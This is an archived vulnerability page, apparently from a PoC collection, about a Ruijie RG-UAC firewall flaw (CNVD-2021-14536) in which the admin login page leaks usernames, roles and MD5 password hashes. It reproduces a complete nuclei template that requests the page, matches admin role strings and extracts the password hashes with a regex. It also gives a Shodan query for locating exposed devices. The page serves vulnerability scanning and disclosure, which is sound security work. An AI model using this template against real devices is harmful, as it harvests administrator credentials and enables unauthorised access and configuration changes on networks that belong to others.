---
title: 'ruijie-password-leak: RG-UAC Ruijie - Password Hashes Leak'
cve: ''
severity: 高危
type: ''
vendor: ruijie
product: Ruijie RG-UAC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-password-leak.yaml
biupoc_url: https://poc.biu.life/ti/10-GTnWZrWDj3nDRCSG7-pyxYPNHcGeWSK9Dt7c98_OF1pH_alSN--vbDEufZJwQA9P4YwaBqJwgACVqDAvnKNpLEJqdsBVF
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-password-leak.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-password-leak.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/6654
---

# ruijie-password-leak: RG-UAC Ruijie - Password Hashes Leak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/10-GTnWZrWDj3nDRCSG7-pyxYPNHcGeWSK9Dt7c98_OF1pH_alSN--vbDEufZJwQA9P4YwaBqJwgACVqDAvnKNpLEJqdsBVF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie RG-UAC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Multiple Firewall Devices from vendor Ruijie Networks are affected by an information leakage vulnerability where credentials are included in the source code of the web admin login interface (usernames, roles, MD5 hashes and additional details of each user). Attackers can use this information to illegally access into the vulnerable devices, obtain sensitive device information and change configurations. The vulnerability is identified by CNVD-2021-14536.

## PoC

```yaml
id: ruijie-password-leak

info:
  name: RG-UAC Ruijie - Password Hashes Leak
  author: ritikchaddha,galoget
  severity: high
  description: |
    Multiple Firewall Devices from vendor Ruijie Networks are affected by an information leakage vulnerability where credentials are included in the source code of the web admin login interface (usernames, roles, MD5 hashes and additional details of each user). Attackers can use this information to illegally access into the vulnerable devices, obtain sensitive device information and change configurations. The vulnerability is identified by CNVD-2021-14536.
  reference:
    - https://forum.butian.net/share/177
    - https://www.ruijie.com.cn/gy/xw-aqtg-zw/86924/
    - https://www.cnvd.org.cn/flaw/show/CNVD-2021-14536
  classification:
    cpe: cpe:2.3:o:ruijie:rg-uac_firmware:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: ruijie
    product: rg-uac_firmware
    shodan-query: http.html:"Get_Verify_Info"
  tags: password,leak,ruijie,exposure,firewall,router,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'contains(tolower(body), ''\"role\":\"super_admin\"'')'
          - 'contains(tolower(body), ''\"role\":\"guest_admin\"'')'
          - 'contains(tolower(body), ''\"role\":\"reporter_admin\"'')'
        condition: or

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body
        regex:
          - '"password":"[a-f0-9]{32}'
# digest: 490a00463044022063cd73196b9b543be456422b499c189fe76f1faa10a5cd7ee07c94e0261d6bf0022029f90ca69a2dc600d325b996b4584f184e09c2f132e8d49634b0e112527ee75a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ruijie-password-leak-rg-uac-ruijie-password-hashes-leak.yaml`](../../pocs/2025/2025_ruijie-password-leak-rg-uac-ruijie-password-hashes-leak.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-password-leak.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-password-leak.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/6654
